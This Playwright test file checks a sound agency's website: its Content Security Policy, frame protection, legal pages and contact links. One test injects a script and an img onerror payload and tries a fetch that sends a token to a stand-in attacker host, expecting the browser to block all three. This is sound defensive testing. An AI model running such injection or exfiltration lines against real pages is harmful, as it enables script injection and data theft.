import { expect, test } from "@playwright/test";
import { stubTurnstile } from "./turnstile";

/** TC-BS-123…TC-BS-127 · BS-R77…BS-R80 · SC-BS-45…47: safety, legal pages, every way to reach the agency. */
const OK = { "access-control-allow-origin": "*", "access-control-allow-headers": "*" };

test("TC-BS-124 the pages work under the security policy and foreign code does not run", async ({ page }) => {
  const broken: string[] = [];
  page.on("console", m => { if (/Content Security Policy/i.test(m.text())) broken.push(m.text()); });
  await stubTurnstile(page);
  await page.route(/supabase\.co\//, r => r.fulfill({ json: [], headers: OK }));
  for (const path of ["./", "lang-en.html", "lang-it.html", "privacy.html", "consent.html", "terms.html", "admin.html"]) {
    await page.goto(path);
    await expect(page.locator('meta[http-equiv="Content-Security-Policy"]')).toHaveCount(1);
    await page.waitForTimeout(400);
    expect(broken, path).toEqual([]);
    await page.evaluate(() => {
      const code = document.createElement("script");
      code.textContent = "window.hacked = true";
      document.body.append(code);
      const img = document.createElement("div");
      img.innerHTML = '<img src="x" onerror="window.hacked = true">';
      document.body.append(img);
    });
    await expect.poll(() => broken.length, path).toBeGreaterThan(1);
    expect(await page.evaluate(() => "hacked" in window), path).toBe(false);
    // stolen data has nowhere to go
    expect(await page.evaluate(() => fetch("https://evil.example/?token=1").then(() => "sent", () => "refused")), path).toBe("refused");
    broken.length = 0;
  }
});

test("TC-BS-125 another page cannot show the cabinet inside itself", async ({ page }) => {
  await page.goto("privacy.html");
  await page.evaluate(() => { const f = document.createElement("iframe"); f.id = "trap"; f.src = "admin.html"; document.body.append(f); });
  const trap = page.frameLocator("#trap");
  await expect(trap.locator("body")).toHaveText("Кабинет открывается только в отдельной вкладке.");
  await expect(trap.locator("button")).toHaveCount(0);
});

test("TC-BS-126 the legal pages name the company, lead to each other and hide empty lines", async ({ page }) => {
  for (const [path, title] of [["privacy.html", "Политика обработки персональных данных"], ["consent.html", "Согласие на обработку персональных данных"], ["terms.html", "Правила сайта"]] as const) {
    await page.goto(path);
    await expect(page.locator("h1")).toHaveText(title);
    await expect(page.locator("main")).toContainText("ООО «Best Sound»");
    for (const cell of await page.locator("main td").allTextContents()) expect(cell.trim()).not.toBe("");
    expect(await page.evaluate(() => document.documentElement.scrollWidth <= document.documentElement.clientWidth)).toBe(true);
    await expect(page.locator('footer a[href$="terms.html"]')).toBeVisible();
    for (const other of ["privacy.html", "consent.html"]) if (other !== path) await expect(page.locator(`main a[href$="${other}"]`).first()).toBeVisible();
  }
});

for (const path of ["./", "lang-en.html", "lang-it.html"]) {
  test(`TC-BS-127 every contact of the agency's own site on ${path}`, async ({ page }) => {
    await stubTurnstile(page);
    await page.route(/supabase\.co\/rest\//, r => r.fulfill({ json: r.request().url().includes("site_content") ? [{ key: "contactPhone", value: "8 900 111-22-33" }] : [], headers: OK }));
    await page.goto(path);
    const box = page.locator("#contacts");
    // a phone changed in the cabinet reaches the call and both messengers
    for (const href of ["tel:+79001112233", "https://t.me/+79001112233"]) await expect(box.locator(`a[href="${href}"]`)).toBeVisible();
    await expect(box.locator('a[href^="https://wa.me/79001112233"]')).toBeVisible();
    for (const start of ["mailto:", "https://vk.com/the.best.sound", "https://www.instagram.com/best.julia/"]) await expect(box.locator(`a[href^="${start}"]`)).toBeVisible();
    await expect(box.locator(".contact-note")).toContainText("Meta");
    for (const tile of await box.locator(".contact-tile").all()) expect((await tile.boundingBox())!.height).toBeGreaterThanOrEqual(44);
    expect(await page.evaluate(() => document.documentElement.scrollWidth <= document.documentElement.clientWidth)).toBe(true);
  });
}
